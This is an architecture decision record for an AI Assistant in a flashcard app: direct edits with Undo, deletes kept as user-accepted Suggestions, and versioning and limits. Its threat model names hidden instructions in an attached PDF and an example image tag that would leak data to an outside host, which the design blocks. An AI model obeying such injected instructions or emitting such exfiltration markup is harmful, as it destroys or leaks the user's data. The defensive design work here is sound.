# The Assistant changes things directly, with Undo; only deletes are Suggestions

> **Changed 2026-12-20 by [ADR 0007](0007-assistant-deletes-with-undo.md):** deletes are direct too, and **Undo** brings deleted **Notes** back with their **Review Log**. Only a whole **Deck**, deletes in a **Chat** that has had a **Source** attached, and **Notes** past 200 in one request are still **Suggestions**.

Decided on 2026-10-02. This replaces the earlier rule (2026-09-30) that the **Assistant** never changes anything directly and every change is a **Suggestion** accepted one by one.

The **User** wants the **Assistant** to work like an agent: "organize my Japanese deck by level" should simply happen, even when it means hundreds of moves and edits. Accepting 300 rows one at a time defeats that. So the **Assistant**'s write tools now create, edit, move and tag **Notes**, and create, rename and move **Decks**, **Subdecks** and **Tags**, directly. Each change is recorded with what it looked like before, and each reply has one **Undo** that reverses everything that request changed. Deleting a **Note**, **Deck** or **Tag** is the exception: it stays a **Suggestion** the **User** accepts or rejects, because a delete also loses **Cards**' **Review Log**, and because a PDF with hidden instructions should never be able to wipe a **Deck**. The **Assistant** has no tools for a **Card**'s schedule (suspend, forget, set due date).

**Undo** skips anything the **User** has since edited by hand, and any new **Note** whose **Cards** have since been reviewed, and says which, so it never throws away the **User**'s own work or study history.

## Considered Options

- **Every change is a Suggestion (the old rule)**: the safest, but tiring for big reorganizations, and not what the **User** asked for.
- **One plan with "Accept all"**: nothing changes until the **User** accepts the whole plan, with lines they can untick. Safe, but still a stop on every request, and the plan can go stale while the **Assistant** works through many tool steps.
- **Direct changes including deletes**: the fastest, but a mistake or a hidden instruction could delete **Notes** and their **Review Log**, and an **Undo** of a delete would have to restore study history too.

## Consequences

- New table `assistant_changes` (one row per change, with a `before` snapshot) and write tools that take lists, so a reorganization fits within the step limit (raised from 8 to 20).
- The Suggestion board design needs a redesign: a done list plus **Undo**, with accept/reject only on delete **Suggestions**.
- Every write tool must call the same server functions as hand edits, so HTML cleaning and **User** checks cannot be skipped.
- **Undo** spots hand edits by a version number on each **Note**, **Deck** and **Tag** (see "Version, not `updated_at`" below), so every edit, move and rename, by hand or by the **Assistant**, must bump it.

## To settle when building milestone 2 (review of 2026-10-02)

- **Card deletions stay Suggestions.** Unticking Production in `updateNote` deletes that Card and its Review Log. The Assistant's `edit_notes` and **Undo** must not be able to do that silently: give `updateNote` an explicit flag only hand edits can set, and have **Undo** apply its "reviewed since" check to any Card it would remove.
- **Undoing `create_deck`** deletes the Deck only when it has no **Notes** and no **Subdecks** (Notes and Subdecks cascade on delete); otherwise it is skipped and named.
- **One item at a time.** Each **Undo** item runs in its own savepoint and is skipped with a reason on conflict (for example a Deck or Tag renamed back onto a name the **User** has taken since). A `rename_tag` onto an existing Tag is a merge, so its `before` records the Note IDs. Mark the reply undone with `UPDATE … SET undone_at = now() WHERE undone_at IS NULL RETURNING`, so a double click can't undo twice.
- **Version, not `updated_at`.** Postgres keeps microseconds and JavaScript milliseconds, so comparing timestamps is fragile. Use an integer `version` on `notes`, `decks` and `tags`, bumped by every write (tagging bumps the Note, moving bumps the Deck).
- **Field patches.** `edit_notes` takes only the fields that change and the server merges them, which is also far cheaper in output tokens. Set `max_tokens` per step and a token budget per request; the 20-step cap alone doesn't limit spend.
- **Images from outside.** A hidden instruction could make the Assistant write `<img src="https://elsewhere/?data">`. Done 2026-10-02: a Content Security Policy `img-src 'self' data: blob:` plus the Supabase Storage host, so such an image never loads.
